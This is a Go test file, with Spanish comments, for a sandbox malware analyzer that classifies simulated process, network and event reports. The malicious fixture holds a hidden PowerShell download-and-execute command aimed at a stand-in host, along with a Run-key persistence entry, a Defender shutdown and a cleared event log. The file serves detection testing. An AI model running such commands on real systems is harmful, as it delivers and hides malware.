package main

import (
	"strings"
	"testing"
)

func TestSandboxVerdicts(t *testing.T) {
	// PDF de estudio: se abre en Edge y nada más
	ok, _ := ParseSBReport([]byte("\ufeff" + `{"name":"Tema5.pdf","seconds":60,"opened":true,"procs":[{"pid":10,"ppid":1,"name":"msedge.exe","path":"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe"},{"pid":11,"ppid":10,"name":"msedge.exe"},{"pid":12,"ppid":1,"name":"WmiPrvSE.exe"}],
	 "files":[{"p":"C:\\Users\\WDAGUtilityAccount\\AppData\\Local\\Microsoft\\Edge\\User Data\\x","s":10}],"decoysTotal":20}`))
	r := BuildDynamic(ok, "pdf")
	if r.Verdict != "Limpio" || r.Viewer != "msedge.exe" || len(r.Procs) != 2 {
		t.Errorf("pdf limpio: %+v", r)
	}
	// Documento que lanza PowerShell que descarga, deja un exe y lo ejecuta, y se instala
	bad, _ := ParseSBReport([]byte(`{"name":"factura.js","seconds":60,"opened":true,"procs":[
	 {"pid":20,"ppid":1,"name":"wscript.exe","cmd":"wscript factura.js"},
	 {"pid":21,"ppid":20,"name":"powershell.exe","cmd":"powershell -w hidden -c (New-Object Net.WebClient).DownloadFile('http://x/a.exe','a.exe'); Start-Process a.exe"},
	 {"pid":22,"ppid":21,"name":"a.exe","path":"C:\\Users\\WDAGUtilityAccount\\AppData\\Local\\Temp\\a.exe"}],
	 "files":[{"p":"C:\\Users\\WDAGUtilityAccount\\AppData\\Local\\Temp\\a.exe","s":5000}],
	 "runNew":[{"k":"HKCU:\\...\\Run\\upd","v":"C:\\Users\\WDAGUtilityAccount\\AppData\\Local\\Temp\\a.exe"}],"decoysTotal":20,"decoysChanged":15}`))
	r = BuildDynamic(bad, "script")
	if r.Verdict != "Peligroso" || len(r.Persist) != 1 || r.Procs[1].Depth != 1 || r.Procs[2].Flag != "peligroso" {
		t.Errorf("malicioso: %+v", r)
	}
	// Combinar: lo estático decía "Sospechoso" por JavaScript, la prueba real sale limpia
	fa := &FAResult{Findings: []Finding{{Level: "warn", Points: 30, Title: "x"}}}
	fa.finish()
	CombineVerdict(fa, BuildDynamic(ok, "pdf"))
	if fa.Verdict != "Sin señales de peligro" || fa.Score > 15 {
		t.Errorf("combinado: %s %d", fa.Verdict, fa.Score)
	}
	// Word sin Office en el entorno: no concluyente
	doc, _ := ParseSBReport([]byte(`{"name":"pedido.docx","seconds":60,"opened":true,"procs":[{"pid":5,"ppid":1,"name":"OpenWith.exe"}],"decoysTotal":20}`))
	if r := BuildDynamic(doc, "office-zip"); r.Verdict != "Limpio" && r.Verdict != "No concluyente" {
		t.Errorf("docx: %+v", r)
	}
}

func TestSandboxNetworkReport(t *testing.T) {
	rep := SBReport{Name: "factura.exe", Seconds: 60, Opened: true,
		Procs:      []SBProc{{PID: 100, PPID: 1, Name: "factura.exe", Path: `C:\Users\WDAGUtilityAccount\Desktop\factura.exe`}, {PID: 200, PPID: 4, Name: "svchost.exe", Path: `C:\Windows\System32\svchost.exe`}},
		DNS:        []SBDNS{{Name: "api.telegram.org", PID: 100, Proc: "factura.exe"}, {Name: "settings-win.data.microsoft.com", PID: 200, Proc: "svchost"}, {Name: "api.telegram.org", PID: 100, Proc: "factura.exe", Status: "9560"}},
		Conns:      []SBConn{{Src: "registro", Proto: "TCP", PID: 100, Proc: "factura.exe", Remote: "45.10.20.30", RPort: 443, State: "Bloqueada"}, {Src: "tabla", Proto: "TCP", PID: 100, Proc: "factura.exe", LPort: 4444, State: "Listen"}},
		Events:     []SBEvt{{T: 3, Log: "PowerShell", ID: 4104, PID: 100, Msg: "Script de PowerShell: iwr http://x"}, {T: 5, Log: "System", ID: 104, Msg: "Se borró el registro"}},
		SvcChanged: []SBSvc{{Name: "WinDefend", Display: "Antivirus de Microsoft Defender", Before: "Running", After: "Stopped"}}}
	res := BuildDynamic(rep, "")
	want := []string{"Busca servidores típicos del malware", "Se conecta directamente a direcciones IP", "Abre puertos", "Detiene la protección", "Borra los registros", "PowerShell"}
	for _, w := range want {
		found := false
		for _, f := range res.Findings {
			if strings.Contains(f.Title, w) {
				found = true
			}
		}
		if !found {
			t.Errorf("falta «%s»: %+v", w, res.Findings)
		}
	}
	if res.Verdict != "Peligroso" {
		t.Errorf("veredicto: %s", res.Verdict)
	}
	if len(res.DNS) != 2 || !res.DNS[0].Mine || res.DNS[1].Flag != "windows" {
		t.Errorf("DNS: %+v", res.DNS)
	}
}

// Caso real: analizar BlueShieldAA.exe en Windows Sandbox salía «Crea un usuario», «Añade un
// usuario a un grupo» y «79 bloques de PowerShell», que eran del propio Windows Sandbox y del
// observador.
func TestSandboxOwnNoise(t *testing.T) {
	rep := SBReport{Name: "BlueShieldAA.exe", Seconds: 60, Opened: true,
		Procs: []SBProc{{PID: 10, PPID: 5, Name: "BlueShieldAA.exe", Path: `C:\Users\WDAGUtilityAccount\Desktop\BlueShieldAA.exe`},
			{PID: 20, PPID: 700, Name: "wlrmdr.exe", Cmd: "-s 0 -f 0"}, {PID: 21, PPID: 700, Name: "rgnupdt.exe"}, {PID: 22, PPID: 700, Name: "WMIADAP.exe"}, {PID: 23, PPID: 21, Name: "LsaIso.exe"}, {PID: 24, PPID: 800, Name: "updater.exe", Path: `C:\Program Files\X\updater.exe`}},
		Events: []SBEvt{{ID: 4720, Log: "Seguridad", Msg: "Se creó una cuenta de usuario. WDAGUtilityAccount"}, {ID: 4732, Log: "Seguridad", Msg: "Se agregó un miembro a un grupo local con seguridad habilitada. WDAGUtilityAccount"},
			{ID: 4104, Log: "PowerShell", PID: 999, Msg: "Script de PowerShell: Get-NetTCPConnection"}}}
	res := BuildDynamic(rep, "")
	for _, f := range res.Findings {
		if f.Points > 0 {
			t.Errorf("no debería haber avisos: %+v", f)
		}
	}
	if res.Verdict != "Limpio" {
		t.Errorf("veredicto %s: %+v", res.Verdict, res.Findings)
	}
	for _, p := range res.Procs {
		if p.Name != "BlueShieldAA.exe" {
			t.Errorf("proceso de Windows en el árbol: %s", p.Name)
		}
	}
}
